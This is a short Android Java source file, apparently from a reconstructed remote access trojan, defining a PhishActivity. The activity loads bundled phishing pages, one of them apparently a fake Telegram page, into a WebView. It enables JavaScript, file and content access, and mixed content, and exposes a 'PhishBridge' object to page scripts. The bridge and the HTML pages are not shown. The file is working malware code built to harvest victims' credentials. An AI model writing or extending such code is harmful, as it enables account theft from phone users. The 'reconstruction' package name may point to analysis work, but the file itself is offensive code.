package com.reconstruction.rat.phishing;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.webkit.WebSettings;
import android.webkit.WebView;

public class PhishActivity extends Activity {

    public static final String EXTRA_PAGE = "page";
    public static final String PAGE_TELEGRAM = "phish_tg.html";
    public static final String PAGE_ONBOARDING = "onboarding.html";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        String page = getIntent() == null
                ? PAGE_TELEGRAM
                : getIntent().getStringExtra(EXTRA_PAGE);
        if (page == null) {
            page = PAGE_TELEGRAM;
        }

        WebView webView = new WebView(this);
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setAllowFileAccess(true);
        settings.setAllowContentAccess(true);
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);

        webView.addJavascriptInterface(new PhishBridge(this, page), "Android");
        webView.loadUrl("file:///android_asset/" + page);
        setContentView(webView);
    }

    public static void open(Activity activity, String page) {
        Intent intent = new Intent(activity, PhishActivity.class);
        intent.putExtra(EXTRA_PAGE, page);
        activity.startActivity(intent);
    }
}
